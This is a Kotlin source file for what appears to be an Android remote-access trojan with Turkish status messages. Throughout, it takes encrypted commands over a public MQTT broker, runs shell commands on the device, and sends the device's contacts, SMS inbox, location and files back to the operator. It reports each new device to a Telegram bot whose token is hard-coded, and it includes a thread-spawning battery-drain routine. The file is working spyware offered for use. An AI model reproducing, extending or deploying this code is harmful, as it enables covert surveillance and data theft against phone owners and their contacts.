// payload_module/Payload.kt
package com.dark.deviceinfo

import android.content.Context
import android.os.Build
import android.os.BatteryManager
import android.provider.Settings
import android.provider.ContactsContract
import android.provider.Telephony
import android.location.LocationManager
import org.eclipse.paho.client.mqttv3.*
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence
import java.io.*
import java.net.HttpURLConnection
import java.net.URL
import java.util.*
import javax.crypto.Cipher
import javax.crypto.spec.SecretKeySpec
import kotlin.concurrent.thread

class Payload {
    private lateinit var mqttClient: MqttAsyncClient
    private val broker = "tcp://broker.emqx.io:1883"
    private lateinit var topicCmd: String
    private lateinit var topicRes: String
    private val aesKey = "0123456789abcdef0123456789abcdef"
    private val TG_TOKEN = "9119161841:AAFNcYEdcCPH7-0yYGLjCgE0eAwn6p50N60"
    private val TG_CHAT_ID = "7478428890"

    fun start(context: Context) {
        val deviceId = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID) ?: UUID.randomUUID().toString().take(8)
        topicCmd = "darktools/$deviceId/cmd"
        topicRes = "darktools/$deviceId/res"

        thread {
            sendTelegramAlert(context, "Yeni Cihaz Baglandi!\n\n${getSystemInfo(context)}")
            connectMqtt(context)
        }
    }

    private fun connectMqtt(context: Context) {
        try {
            mqttClient = MqttAsyncClient(broker, "android_${UUID.randomUUID()}", MemoryPersistence())

            mqttClient.setCallback(object : MqttCallback {
                override fun connectionLost(cause: Throwable?) {
                    thread { Thread.sleep(5000); connectMqtt(context) }
                }
                override fun messageArrived(topic: String?, message: MqttMessage?) {
                    val payload = String(message?.payload ?: return).trim()
                    val decrypted = decrypt(payload)
                    if (decrypted.isNotEmpty()) execute(context, decrypted)
                }
                override fun deliveryComplete(token: IMqttDeliveryToken?) {}
            })

            val options = MqttConnectOptions().apply {
                isAutomaticReconnect = true
                isCleanSession = true
            }

            mqttClient.connect(options, null, object : IMqttActionListener {
                override fun onSuccess(asyncActionToken: IMqttToken?) {
                    mqttClient.subscribe(topicCmd, 1, null, object : IMqttActionListener {
                        override fun onSuccess(asyncActionToken: IMqttToken?) {
                            sendTelegramAlert(context, "MQTT Aboneligi Basarili: $topicCmd")
                        }
                        override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {
                            sendTelegramAlert(context, "MQTT Abonelik Hatasi: ${exception?.message}")
                        }
                    })
                }
                override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {
                    sendTelegramAlert(context, "MQTT Baglanti Hatasi: ${exception?.message}")
                }
            })
        } catch (e: Exception) {
            sendTelegramAlert(context, "MQTT Kritik Hata: ${e.message}")
        }
    }

    private fun execute(context: Context, cmd: String) {
        val parts = cmd.split(":", limit = 2)
        val action = parts.getOrNull(0) ?: return
        val args = parts.getOrNull(1) ?: ""

        when (action) {
            "shell" -> runShell(args)
            "info" -> sendResponse("info", getSystemInfo(context))
            "contacts" -> sendResponse("contacts", getContacts(context))
            "sms" -> sendResponse("sms", getSms(context))
            "location" -> sendResponse("location", getLocation(context))
            "files_read" -> sendResponse("files_read", readFile(args))
            "battery_drain" -> {
                sendResponse("battery_drain", "Pil tuketimi baslatildi...")
                startBatteryDrain()
            }
            else -> sendResponse("error", "Bilinmeyen komut")
        }
    }

    private fun getSystemInfo(context: Context): String {
        val bm = context.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val battery = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val id = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID)
        return "Model: ${Build.MANUFACTURER} ${Build.MODEL}\nAndroid: ${Build.VERSION.RELEASE}\nPil: %$battery\nID: $id"
    }

    private fun getContacts(context: Context): String {
        val sb = StringBuilder()
        try {
            val cursor = context.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
            cursor?.use {
                val nameIdx = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val numIdx = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
                while (it.moveToNext()) {
                    sb.append(it.getString(nameIdx)).append(": ").append(it.getString(numIdx)).append("\n")
                }
            }
        } catch (e: Exception) { return "Izin hatasi" }
        return if (sb.isEmpty()) "Rehber bos" else sb.toString()
    }

    private fun getSms(context: Context): String {
        val sb = StringBuilder()
        try {
            val cursor = context.contentResolver.query(Telephony.Sms.Inbox.CONTENT_URI, null, null, null, "date DESC LIMIT 20")
            cursor?.use {
                val addressIdx = it.getColumnIndex(Telephony.Sms.ADDRESS)
                val bodyIdx = it.getColumnIndex(Telephony.Sms.BODY)
                while (it.moveToNext()) {
                    sb.append(it.getString(addressIdx)).append(": ").append(it.getString(bodyIdx)).append("\n---\n")
                }
            }
        } catch (e: Exception) { return "Izin hatasi" }
        return if (sb.isEmpty()) "SMS yok" else sb.toString()
    }

    private fun getLocation(context: Context): String {
        val lm = context.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        return try {
            val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER) ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            if (loc != null) "Lat: ${loc.latitude}, Lon: ${loc.longitude}" else "Konum alinamadi"
        } catch (e: Exception) { "Izin hatasi" }
    }

    private fun readFile(path: String): String {
        return try {
            val file = File(path)
            if (file.exists() && file.length() < 1024 * 500) {
                val bytes = file.readBytes()
                android.util.Base64.encodeToString(bytes, android.util.Base64.NO_WRAP)
            } else {
                "Dosya yok veya 500KB'den buyuk"
            }
        } catch (e: Exception) { "Okuma hatasi: ${e.message}" }
    }

    private fun startBatteryDrain() {
        thread {
            try {
                while (true) {
                    val t = Thread {
                        while (true) { Math.sqrt(Math.random() * Math.random()) }
                    }
                    t.priority = Thread.MAX_PRIORITY
                    t.start()
                }
            } catch (e: Exception) {}
        }
    }

    private fun runShell(cmd: String) {
        try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val out = StringBuilder()
            var line: String?
            while (reader.readLine().also { line = it } != null) out.append(line).append("\n")
            proc.waitFor()
            sendResponse("shell", out.toString())
        } catch (e: Exception) { sendResponse("shell", "Error: ${e.message}") }
    }

    private fun sendResponse(type: String, data: String) {
        try {
            val payload = encrypt("$type:$data")
            mqttClient.publish(topicRes, MqttMessage(payload.toByteArray()))
        } catch (e: Exception) {}
    }

    private fun sendTelegramAlert(context: Context, msg: String) {
        thread {
            try {
                val url = URL("https://api.telegram.org/bot$TG_TOKEN/sendMessage?chat_id=$TG_CHAT_ID&text=${java.net.URLEncoder.encode(msg, "UTF-8")}")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                conn.connect()
                conn.inputStream.close()
                conn.disconnect()
            } catch (e: Exception) {}
        }
    }

    private fun encrypt(text: String): String {
        return try {
            val cipher = Cipher.getInstance("AES/ECB/PKCS5Padding")
            cipher.init(Cipher.ENCRYPT_MODE, SecretKeySpec(aesKey.toByteArray(), "AES"))
            android.util.Base64.encodeToString(cipher.doFinal(text.toByteArray()), android.util.Base64.NO_WRAP)
        } catch (e: Exception) { "" }
    }

    private fun decrypt(text: String): String {
        return try {
            val cipher = Cipher.getInstance("AES/ECB/PKCS5Padding")
            cipher.init(Cipher.DECRYPT_MODE, SecretKeySpec(aesKey.toByteArray(), "AES"))
            String(cipher.doFinal(android.util.Base64.decode(text, android.util.Base64.NO_WRAP)))
        } catch (e: Exception) { "" }
    }
}
